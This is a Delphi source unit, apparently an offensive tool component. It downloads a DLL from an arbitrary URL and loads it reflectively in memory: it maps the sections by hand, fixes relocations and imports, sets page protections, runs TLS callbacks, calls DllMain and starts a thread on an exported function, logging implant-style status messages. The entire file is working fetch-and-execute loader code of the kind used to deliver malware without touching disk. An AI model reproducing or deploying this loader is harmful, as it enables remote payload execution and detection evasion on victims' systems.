unit ReflectiveLoader;

interface

uses
  Windows, SysUtils, Classes;

const
  IMAGE_REL_BASED_DIR64 = 10;
  IMAGE_REL_BASED_HIGHLOW = 3;
  IMAGE_REL_BASED_HIGH = 1;
  IMAGE_REL_BASED_LOW = 2;
  IMAGE_REL_BASED_ABSOLUTE = 0;

type
  TPEHeaders = record
    FileBuffer: Pointer;
    FileSize: DWORD;
    ImageNtHeaders: PImageNtHeaders;
    ImageSectionHeader: PImageSectionHeader;
    ImportDataDir: PImageDataDirectory;
    BaseRelocDataDir: PImageDataDirectory;
    TLSDataDir: PImageDataDirectory;
    ExceptionDataDir: PImageDataDirectory;
    ExportDataDir: PImageDataDirectory;
    IsDLLFile: Boolean;
  end;
  PPEHeaders = ^TPEHeaders;

  // Define image base relocation structure
  TImageBaseRelocation = record
    VirtualAddress: DWORD;
    SizeOfBlock: DWORD;
  end;
  PImageBaseRelocation = ^TImageBaseRelocation;

  TDllMain = function(hInstDll: HINST; dwReason: DWORD; lpReserved: Pointer): BOOL; stdcall;
  TExportedFunction = procedure; stdcall;

function LoadRemoteDLL(const URL: string; const ExportedFunctionName: string = ''): string;
function InitializePEStruct(var PEHdrs: TPEHeaders; PayloadData: TBytes): Boolean;
function LocalReflectiveDllExec(var PEHdrs: TPEHeaders; const ExportedFuncName: string = ''): string;

implementation

uses
  WinInet;

type
  PBaseRelocationEntry = ^TBaseRelocationEntry;
  TBaseRelocationEntry = packed record
    Offset: Word;
    TypeField: Word;
  end;

  PImageRuntimeFunctionEntry = ^TImageRuntimeFunctionEntry;
  TImageRuntimeFunctionEntry = packed record
    BeginAddress: DWORD;
    EndAddress: DWORD;
    UnwindInfoAddress: DWORD;
  end;

  // Ensure we use the correct architecture-specific structures
  TImageOptionalHeader = 
  {$IFDEF WIN64}
    TImageOptionalHeader64
  {$ELSE}
    TImageOptionalHeader32
  {$ENDIF};
  PImageOptionalHeader = ^TImageOptionalHeader;

  TImageThunkData = 
  {$IFDEF WIN64}
    TImageThunkData64
  {$ELSE}
    TImageThunkData32
  {$ENDIF};
  PImageThunkData = ^TImageThunkData;

  // TLS (Thread Local Storage) structures
  TImageTlsDirectory = record
    StartAddressOfRawData: ULONGLONG;
    EndAddressOfRawData: ULONGLONG;
    AddressOfIndex: PULONGLONG;
    AddressOfCallBacks: PPOINTER;
    SizeOfZeroFill: DWORD;
    Characteristics: DWORD;
  end;
  PImageTlsDirectory = ^TImageTlsDirectory;

  TImageTlsCallback = procedure(DllHandle: Pointer; Reason: DWORD; Reserved: Pointer); stdcall;
  PImageTlsCallback = ^TImageTlsCallback;
  PPImageTlsCallback = ^PImageTlsCallback; // Pointer to array of function pointers

{ Helper Functions }

{$IFDEF WIN64}
// RtlAddFunctionTable is only available in 64-bit Windows
function RtlAddFunctionTable(FunctionTable: Pointer; EntryCount: DWORD; BaseAddress: DWORD64): BOOL; stdcall;
  external 'kernel32.dll' name 'RtlAddFunctionTable';
{$ENDIF}

function HIWORD(l: DWORD): WORD;
begin
  Result := (l shr 16) and $FFFF;
end;

function LOWORD(l: DWORD): WORD;
begin
  Result := l and $FFFF;
end;

function PtrAdd(Ptr: Pointer; Offset: NativeUInt): Pointer; inline;
begin
  Result := Pointer(NativeUInt(Ptr) + Offset);
end;

function CompareStringASCII(str1, str2: PAnsiChar): Boolean;
var
  i: Integer;
begin
  i := 0;
  while (str1[i] <> #0) and (str2[i] <> #0) do
  begin
    if str1[i] <> str2[i] then
      Exit(False);
    Inc(i);
  end;
  // Check if both strings ended at the same position
  Result := (str1[i] = #0) and (str2[i] = #0);
end;

{ PE Structure Initialization }

function InitializePEStruct(var PEHdrs: TPEHeaders; PayloadData: TBytes): Boolean;
var
  DosHeader: PImageDosHeader;
begin
  Result := False;
  
  if Length(PayloadData) < SizeOf(TImageDosHeader) then
    Exit;

  PEHdrs.FileBuffer := @PayloadData[0];
  DosHeader := PImageDosHeader(PEHdrs.FileBuffer);
  
  PEHdrs.ImageNtHeaders := PImageNtHeaders(NativeUInt(PEHdrs.FileBuffer) + DWORD(DosHeader^._lfanew));
  PEHdrs.FileSize := PEHdrs.ImageNtHeaders^.OptionalHeader.SizeOfImage;

  if PEHdrs.ImageNtHeaders^.Signature <> IMAGE_NT_SIGNATURE then
    Exit;

  PEHdrs.IsDLLFile := (PEHdrs.ImageNtHeaders^.FileHeader.Characteristics and IMAGE_FILE_DLL) <> 0;

  PEHdrs.ImageSectionHeader := PImageSectionHeader(NativeUInt(PEHdrs.ImageNtHeaders) + 
    SizeOf(DWORD) + SizeOf(TImageFileHeader) + PEHdrs.ImageNtHeaders^.FileHeader.SizeOfOptionalHeader);

  PEHdrs.ImportDataDir := @PEHdrs.ImageNtHeaders^.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
  PEHdrs.BaseRelocDataDir := @PEHdrs.ImageNtHeaders^.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
  PEHdrs.TLSDataDir := @PEHdrs.ImageNtHeaders^.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS];
  PEHdrs.ExceptionDataDir := @PEHdrs.ImageNtHeaders^.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION];
  PEHdrs.ExportDataDir := @PEHdrs.ImageNtHeaders^.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];

  Result := True;
end;

{ Fix Relocations }

function FixReloc(BaseRelocDataDir: PImageDataDirectory; PEBaseAddress, PreferableAddress: NativeUInt): Boolean;
var
  ImgBaseRelocation: PImageBaseRelocation;
  DeltaOffset: NativeInt;
  BaseRelocEntry: PBaseRelocationEntry;
  RelocPtr: PNativeUInt;
  RelocDWORD: PDWORD;
  RelocWORD: PWORD;
begin
  Result := True;
  
  if (BaseRelocDataDir = nil) or (BaseRelocDataDir^.VirtualAddress = 0) then
    Exit;

  ImgBaseRelocation := PImageBaseRelocation(PEBaseAddress + BaseRelocDataDir^.VirtualAddress);
  DeltaOffset := NativeInt(PEBaseAddress - PreferableAddress);

  while ImgBaseRelocation^.VirtualAddress <> 0 do
  begin
    BaseRelocEntry := PBaseRelocationEntry(NativeUInt(ImgBaseRelocation) + SizeOf(TImageBaseRelocation));

    while NativeUInt(BaseRelocEntry) < (NativeUInt(ImgBaseRelocation) + ImgBaseRelocation^.SizeOfBlock) do
    begin
      case (BaseRelocEntry^.TypeField shr 12) of
        IMAGE_REL_BASED_DIR64:
        begin
          RelocPtr := PNativeUInt(PEBaseAddress + ImgBaseRelocation^.VirtualAddress + (BaseRelocEntry^.Offset and $FFF));
          Inc(RelocPtr^, DeltaOffset);
        end;
        IMAGE_REL_BASED_HIGHLOW:
        begin
          RelocDWORD := PDWORD(PEBaseAddress + ImgBaseRelocation^.VirtualAddress + (BaseRelocEntry^.Offset and $FFF));
          Inc(RelocDWORD^, DWORD(DeltaOffset));
        end;
        IMAGE_REL_BASED_HIGH:
        begin
          RelocWORD := PWORD(PEBaseAddress + ImgBaseRelocation^.VirtualAddress + (BaseRelocEntry^.Offset and $FFF));
          Inc(RelocWORD^, HIWORD(DWORD(DeltaOffset)));
        end;
        IMAGE_REL_BASED_LOW:
        begin
          RelocWORD := PWORD(PEBaseAddress + ImgBaseRelocation^.VirtualAddress + (BaseRelocEntry^.Offset and $FFF));
          Inc(RelocWORD^, LOWORD(DWORD(DeltaOffset)));
        end;
        IMAGE_REL_BASED_ABSOLUTE:
          Break;
      else
        Result := False;
        Exit;
      end;

      Inc(BaseRelocEntry);
    end;

    ImgBaseRelocation := PImageBaseRelocation(BaseRelocEntry);
  end;
end;

{ Fix Import Address Table }

function FixImportAddressTable(var PEHdrs: TPEHeaders; ModulePtr: Pointer): Boolean;
var
  ImportsDir: PImageDataDirectory;
  ImportDesc: PImageImportDescriptor;
  LibName: PAnsiChar;
  hModule: THandle;
  FieldThunk, OriginThunk: PImageThunkData;
  ImportByName: PImageImportByName;
  FuncName: PAnsiChar;
  FuncAddr: Pointer;
begin
  Result := True;
  ImportsDir := PEHdrs.ImportDataDir;

  if (ImportsDir = nil) or (ImportsDir^.VirtualAddress = 0) then
    Exit;

  ImportDesc := PImageImportDescriptor(NativeUInt(ModulePtr) + ImportsDir^.VirtualAddress);

  while (ImportDesc^.Name <> 0) do
  begin
    LibName := PAnsiChar(NativeUInt(ModulePtr) + ImportDesc^.Name);
    hModule := LoadLibraryA(LibName);

    if hModule = 0 then
    begin
      Result := False;
      Exit;
    end;

    if ImportDesc^.OriginalFirstThunk <> 0 then
      OriginThunk := PImageThunkData(NativeUInt(ModulePtr) + ImportDesc^.OriginalFirstThunk)
    else
      OriginThunk := PImageThunkData(NativeUInt(ModulePtr) + ImportDesc^.FirstThunk);

    FieldThunk := PImageThunkData(NativeUInt(ModulePtr) + ImportDesc^.FirstThunk);

    while OriginThunk^.AddressOfData <> 0 do
    begin
      if (OriginThunk^.Ordinal and IMAGE_ORDINAL_FLAG) <> 0 then
      begin
        // Import by ordinal
        FuncAddr := GetProcAddress(hModule, PAnsiChar(OriginThunk^.Ordinal and $FFFF));
      end
      else
      begin
        // Import by name
        ImportByName := PImageImportByName(NativeUInt(ModulePtr) + NativeUInt(OriginThunk^.AddressOfData));
        FuncName := @ImportByName^.Name;
        FuncAddr := GetProcAddress(hModule, FuncName);
      end;

      if FuncAddr = nil then
      begin
        Result := False;
        Exit;
      end;

      FieldThunk^._Function := NativeUInt(FuncAddr);

      Inc(FieldThunk);
      Inc(OriginThunk);
    end;

    Inc(ImportDesc);
  end;
end;

{ Fix Memory Permissions }

function FixMemPermissions(PEBaseAddress: NativeUInt; ImgNtHdrs: PImageNtHeaders; 
  ImgSecHdr: PImageSectionHeader): Boolean;
var
  i: Integer;
  Protection, OldProtection: DWORD;
  SectionHeader: PImageSectionHeader;
begin
  Result := True;
  SectionHeader := ImgSecHdr;

  for i := 0 to ImgNtHdrs^.FileHeader.NumberOfSections - 1 do
  begin
    Protection := 0;

    if (SectionHeader^.SizeOfRawData = 0) or (SectionHeader^.VirtualAddress = 0) then
    begin
      Inc(SectionHeader);
      Continue;
    end;

    // Determine protection based on section characteristics
    if (SectionHeader^.Characteristics and IMAGE_SCN_MEM_EXECUTE) <> 0 then
    begin
      if (SectionHeader^.Characteristics and IMAGE_SCN_MEM_WRITE) <> 0 then
      begin
        if (SectionHeader^.Characteristics and IMAGE_SCN_MEM_READ) <> 0 then
          Protection := PAGE_EXECUTE_READWRITE
        else
          Protection := PAGE_EXECUTE_WRITECOPY;
      end
      else if (SectionHeader^.Characteristics and IMAGE_SCN_MEM_READ) <> 0 then
        Protection := PAGE_EXECUTE_READ
      else
        Protection := PAGE_EXECUTE;
    end
    else if (SectionHeader^.Characteristics and IMAGE_SCN_MEM_WRITE) <> 0 then
    begin
      if (SectionHeader^.Characteristics and IMAGE_SCN_MEM_READ) <> 0 then
        Protection := PAGE_READWRITE
      else
        Protection := PAGE_WRITECOPY;
    end
    else if (SectionHeader^.Characteristics and IMAGE_SCN_MEM_READ) <> 0 then
      Protection := PAGE_READONLY;

    if Protection <> 0 then
    begin
      if not VirtualProtect(Pointer(PEBaseAddress + SectionHeader^.VirtualAddress),
        SectionHeader^.SizeOfRawData, Protection, OldProtection) then
      begin
        Result := False;
        Exit;
      end;
    end;

    Inc(SectionHeader);
  end;
end;

{ Set Exception Handlers }

function SetExceptionHandlers(var PEHdrs: TPEHeaders; PEBaseAddress: Pointer): Boolean;
{$IFDEF WIN64}
var
  RuntimeFuncEntry: Pointer;
{$ENDIF}
begin
  Result := True;

  {$IFDEF WIN64}
  // Exception handler registration is only needed for 64-bit
  // 32-bit uses SEH (Structured Exception Handling) automatically
  if (PEHdrs.ExceptionDataDir^.Size <> 0) and (PEHdrs.ExceptionDataDir^.VirtualAddress <> 0) then
  begin
    RuntimeFuncEntry := Pointer(NativeUInt(PEBaseAddress) + PEHdrs.ExceptionDataDir^.VirtualAddress);
    
    if not RtlAddFunctionTable(RuntimeFuncEntry, 
      PEHdrs.ExceptionDataDir^.Size div SizeOf(TImageRuntimeFunctionEntry),
      NativeUInt(PEBaseAddress)) then
    begin
      Result := False;
    end;
  end;
  {$ENDIF}
end;

{ Execute TLS Callbacks }

function ExecTLSCallbacks(var PEHdrs: TPEHeaders; BaseAddress: Pointer): Boolean;
var
  TlsDirectory: PImageTlsDirectory;
  ArrayOfCallbacks: PImageTlsCallback;
  Callback: TImageTlsCallback;
begin
  Result := True;

  if (PEHdrs.TLSDataDir^.Size > 0) and (PEHdrs.TLSDataDir^.VirtualAddress <> 0) then
  begin
    TlsDirectory := PImageTlsDirectory(NativeUInt(BaseAddress) + PEHdrs.TLSDataDir^.VirtualAddress);
    
    // Get the array of callbacks (pointer to array of function pointers)
    ArrayOfCallbacks := PImageTlsCallback(TlsDirectory^.AddressOfCallBacks);

    if Assigned(ArrayOfCallbacks) then
    begin
      while Assigned(ArrayOfCallbacks^) do
      begin
        try
          Callback := TImageTlsCallback(ArrayOfCallbacks^);
          Callback(BaseAddress, DLL_PROCESS_ATTACH, nil);
          
          // Move to next callback in the array
          Inc(ArrayOfCallbacks);
        except
          Result := False;
          Exit;
        end;
      end;
    end;
  end;
end;

{ Fetch Exported Function Address }

function FetchExportedFunctionAddress(ExportDataDir: PImageDataDirectory; 
  PEBaseAddress: NativeUInt; const FuncName: AnsiString): Pointer;
var
  ExportDir: PImageExportDirectory;
  FunctionNameArray: PDWORD;
  FunctionAddressArray: PDWORD;
  FunctionOrdinalArray: PWORD;
  i: Integer;
  NameRVA: DWORD;
  FunctionName: PAnsiChar;
  Ordinal: DWORD;
  FunctionRVA: DWORD;
begin
  Result := nil;

  if (ExportDataDir = nil) or (ExportDataDir^.VirtualAddress = 0) then
    Exit;

  ExportDir := PImageExportDirectory(PEBaseAddress + ExportDataDir^.VirtualAddress);
  FunctionNameArray := PDWORD(PEBaseAddress + ExportDir^.AddressOfNames);
  FunctionAddressArray := PDWORD(PEBaseAddress + ExportDir^.AddressOfFunctions);
  FunctionOrdinalArray := PWORD(PEBaseAddress + ExportDir^.AddressOfNameOrdinals);

  for i := 0 to Integer(ExportDir^.NumberOfNames) - 1 do
  begin
    NameRVA := PDWORD(NativeUInt(FunctionNameArray) + DWORD(i * SizeOf(DWORD)))^;
    FunctionName := PAnsiChar(PEBaseAddress + NameRVA);

    if CompareStringASCII(FunctionName, PAnsiChar(FuncName)) then
    begin
      Ordinal := PWORD(NativeUInt(FunctionOrdinalArray) + WORD(i * SizeOf(WORD)))^;
      
      if Ordinal < ExportDir^.NumberOfFunctions then
      begin
        FunctionRVA := PDWORD(NativeUInt(FunctionAddressArray) + DWORD(Ordinal * SizeOf(DWORD)))^;
        Result := Pointer(PEBaseAddress + FunctionRVA);
        Exit;
      end;
    end;
  end;
end;

{ Local Reflective DLL Execution }

function LocalReflectiveDllExec(var PEHdrs: TPEHeaders; const ExportedFuncName: string = ''): string;
var
  PEBaseAddress: Pointer;
  SectionHeaders: PImageSectionHeader;
  Dest, Source: Pointer;
  Size: DWORD;
  i: Integer;
  ExportedFuncAddress: Pointer;
  EntryPoint: Pointer;
  DllMain: TDllMain;
  hThread: THandle;
  ThreadId: DWORD;
  ExitCode: DWORD;
  ExportedFunc: TExportedFunction;
begin
  Result := '';

  // Allocate memory for the DLL
  PEBaseAddress := VirtualAlloc(Pointer(PEHdrs.ImageNtHeaders^.OptionalHeader.ImageBase),
    PEHdrs.FileSize, MEM_RESERVE or MEM_COMMIT, PAGE_READWRITE);

  if PEBaseAddress = nil then
  begin
    Result := Result + sLineBreak + '[-] Failed to allocate memory at preferred address: ' + 
      IntToStr(GetLastError());
    
    // Try allocating anywhere
    PEBaseAddress := VirtualAlloc(nil, PEHdrs.FileSize, MEM_RESERVE or MEM_COMMIT, PAGE_READWRITE);
    
    if PEBaseAddress = nil then
    begin
      Result := Result + sLineBreak + '[-] Failed to allocate memory: ' + IntToStr(GetLastError());
      Exit;
    end;
  end;

  // Copy headers
  CopyMemory(PEBaseAddress, PEHdrs.FileBuffer, PEHdrs.ImageNtHeaders^.OptionalHeader.SizeOfHeaders);

  // Copy sections
  SectionHeaders := PEHdrs.ImageSectionHeader;
  for i := 0 to PEHdrs.ImageNtHeaders^.FileHeader.NumberOfSections - 1 do
  begin
    Dest := Pointer(NativeUInt(PEBaseAddress) + SectionHeaders^.VirtualAddress);
    Source := Pointer(NativeUInt(PEHdrs.FileBuffer) + SectionHeaders^.PointerToRawData);
    Size := SectionHeaders^.SizeOfRawData;

    if Size > 0 then
      CopyMemory(Dest, Source, Size);

    Inc(SectionHeaders);
  end;
  Result := Result + sLineBreak + '[+] DLL sections copied';

  // Fix relocations if needed
  if NativeUInt(PEBaseAddress) <> PEHdrs.ImageNtHeaders^.OptionalHeader.ImageBase then
  begin
    if not FixReloc(PEHdrs.BaseRelocDataDir, NativeUInt(PEBaseAddress), 
      PEHdrs.ImageNtHeaders^.OptionalHeader.ImageBase) then
      Result := Result + sLineBreak + '[-] Failed to fix relocations: ' + IntToStr(GetLastError())
    else
      Result := Result + sLineBreak + '[+] Relocations fixed';
  end;

  // Fix imports
  if not FixImportAddressTable(PEHdrs, PEBaseAddress) then
    Result := Result + sLineBreak + '[-] Failed to fix IAT: ' + IntToStr(GetLastError())
  else
    Result := Result + sLineBreak + '[+] IAT fixed';

  // Fix memory permissions
  if not FixMemPermissions(NativeUInt(PEBaseAddress), PEHdrs.ImageNtHeaders, 
    PEHdrs.ImageSectionHeader) then
    Result := Result + sLineBreak + '[-] Failed to fix memory permissions: ' + IntToStr(GetLastError())
  else
    Result := Result + sLineBreak + '[+] Memory permissions fixed';

  // Set exception handlers
  if not SetExceptionHandlers(PEHdrs, PEBaseAddress) then
    Result := Result + sLineBreak + '[-] Failed to set exception handlers: ' + IntToStr(GetLastError())
  else
    Result := Result + sLineBreak + '[+] Exception handlers set';

  // Calculate entry point
  EntryPoint := Pointer(NativeUInt(PEBaseAddress) + 
    PEHdrs.ImageNtHeaders^.OptionalHeader.AddressOfEntryPoint);

  // Execute TLS callbacks
  if not ExecTLSCallbacks(PEHdrs, PEBaseAddress) then
    Result := Result + sLineBreak + '[-] TLS callback failed: ' + IntToStr(GetLastError())
  else
    Result := Result + sLineBreak + '[+] TLS callbacks executed (if exists)';

  // Get exported function if specified
  ExportedFuncAddress := nil;
  if (ExportedFuncName <> '') and (PEHdrs.ExportDataDir^.Size <> 0) then
  begin
    ExportedFuncAddress := FetchExportedFunctionAddress(PEHdrs.ExportDataDir, 
      NativeUInt(PEBaseAddress), AnsiString(ExportedFuncName));
    
    if ExportedFuncAddress <> nil then
      Result := Result + sLineBreak + '[+] Exported function fetched!'
    else
      Result := Result + sLineBreak + '[-] Failed to fetch exported function';
  end;

  // Display information
  Result := Result + sLineBreak + sLineBreak + '[+] DLL base address: 0x' + 
    IntToHex(NativeUInt(PEBaseAddress), 16);
  
  if ExportedFuncName <> '' then
    Result := Result + sLineBreak + '[+] Exported function: ' + ExportedFuncName;
  
  Result := Result + sLineBreak + '[+] DLL size: ' + IntToStr(PEHdrs.FileSize);
  Result := Result + sLineBreak + '[+] Entry point address: 0x' + 
    IntToHex(NativeUInt(EntryPoint), 16);
  
  if ExportedFuncAddress <> nil then
    Result := Result + sLineBreak + '[+] Exported function address: 0x' + 
      IntToHex(NativeUInt(ExportedFuncAddress), 16);

  // Call DllMain
  DllMain := TDllMain(EntryPoint);
  if DllMain(HINST(PEBaseAddress), DLL_PROCESS_ATTACH, nil) then
    Result := Result + sLineBreak + '[+] DLL executed!'
  else
    Result := Result + sLineBreak + '[-] DllMain returned FALSE';

  // Execute exported function if found
  if ExportedFuncAddress <> nil then
  begin
    hThread := CreateThread(nil, 0, @TExportedFunction(ExportedFuncAddress), 
      nil, 0, ThreadId);
    
    if hThread <> 0 then
    begin
      // Wait for thread to complete
      repeat
        if not GetExitCodeThread(hThread, ExitCode) then
        begin
          Result := Result + sLineBreak + '[-] Failed to get exit code: ' + 
            IntToStr(GetLastError());
          TerminateThread(hThread, 1);
          Break;
        end;

        if ExitCode <> STILL_ACTIVE then
          Break;

        Sleep(100);
      until False;

      CloseHandle(hThread);
    end
    else
      Result := Result + sLineBreak + '[-] Failed to create thread: ' + IntToStr(GetLastError());
  end;

  // Free memory
  if not VirtualFree(PEBaseAddress, 0, MEM_RELEASE) then
    Result := Result + sLineBreak + sLineBreak + '[-] Failed to free allocation: ' + 
      IntToStr(GetLastError())
  else
    Result := Result + sLineBreak + sLineBreak + '[+] Allocation freed';
end;

{ Download DLL from URL }

function DownloadFromURL(const URL: string): TBytes;
var
  hSession, hConnect: HINTERNET;
  Buffer: array[0..4095] of Byte;
  BytesRead: DWORD;
  Stream: TMemoryStream;
begin
  SetLength(Result, 0);
  Stream := TMemoryStream.Create;
  try
    hSession := InternetOpen('DelphiReflectiveLoader', INTERNET_OPEN_TYPE_DIRECT, nil, nil, 0);
    if hSession = nil then
      Exit;

    try
      hConnect := InternetOpenUrl(hSession, PChar(URL), nil, 0, 
        INTERNET_FLAG_RELOAD or INTERNET_FLAG_NO_CACHE_WRITE, 0);
      
      if hConnect = nil then
        Exit;

      try
        repeat
          BytesRead := 0;
          if not InternetReadFile(hConnect, @Buffer[0], SizeOf(Buffer), BytesRead) then
            Break;
          
          if BytesRead = 0 then
            Break;
          
          Stream.WriteBuffer(Buffer[0], BytesRead);
        until False;

        SetLength(Result, Stream.Size);
        Stream.Position := 0;
        Stream.ReadBuffer(Result[0], Stream.Size);
      finally
        InternetCloseHandle(hConnect);
      end;
    finally
      InternetCloseHandle(hSession);
    end;
  finally
    Stream.Free;
  end;
end;

{ Main Function: Load Remote DLL }

function LoadRemoteDLL(const URL: string; const ExportedFunctionName: string = ''): string;
var
  PayloadData: TBytes;
  PEHdrs: TPEHeaders;
begin
  Result := '';

  // Download DLL
  PayloadData := DownloadFromURL(URL);
  
  if Length(PayloadData) = 0 then
  begin
    Result := '[-] Failed to download DLL from URL';
    Exit;
  end;

  Result := Result + '[+] DLL downloaded (' + IntToStr(Length(PayloadData)) + ' bytes)';

  // Initialize PE structure
  if not InitializePEStruct(PEHdrs, PayloadData) then
  begin
    Result := Result + sLineBreak + '[-] Failed to initialize DLL structure: ' + 
      IntToStr(GetLastError());
    Exit;
  end;

  Result := Result + sLineBreak + '[+] DLL structure initialized';

  // Execute the DLL
  if ExportedFunctionName <> '' then
    Result := Result + LocalReflectiveDllExec(PEHdrs, ExportedFunctionName)
  else
    Result := Result + LocalReflectiveDllExec(PEHdrs);
end;

end.

